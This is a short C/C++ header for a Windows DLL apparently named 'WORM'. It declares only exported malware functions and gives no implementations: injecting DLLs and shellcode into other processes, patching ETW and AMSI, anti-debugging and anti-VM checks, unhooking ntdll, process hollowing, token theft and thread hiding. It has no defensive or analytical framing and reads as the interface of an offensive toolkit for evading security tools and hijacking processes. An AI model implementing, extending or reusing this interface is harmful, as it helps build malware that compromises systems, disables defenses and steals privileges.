#pragma once
#include <windows.h>

#ifdef WORM_EXPORTS
#define WORM_API __declspec(dllexport)
#else
#define WORM_API __declspec(dllimport)
#endif

extern "C" {

WORM_API int inject_dll(DWORD pid, const char* dll_path);
WORM_API int inject_shellcode(DWORD pid, const unsigned char* sc, SIZE_T size);
WORM_API int patch_etw();
WORM_API int patch_amsi();
WORM_API int anti_debug();
WORM_API int anti_vm();
WORM_API int unhook_ntdll();
WORM_API int hollow_process(const char* target_exe, const char* payload_exe);
WORM_API int steal_token(DWORD pid);
WORM_API int hide_thread();

}
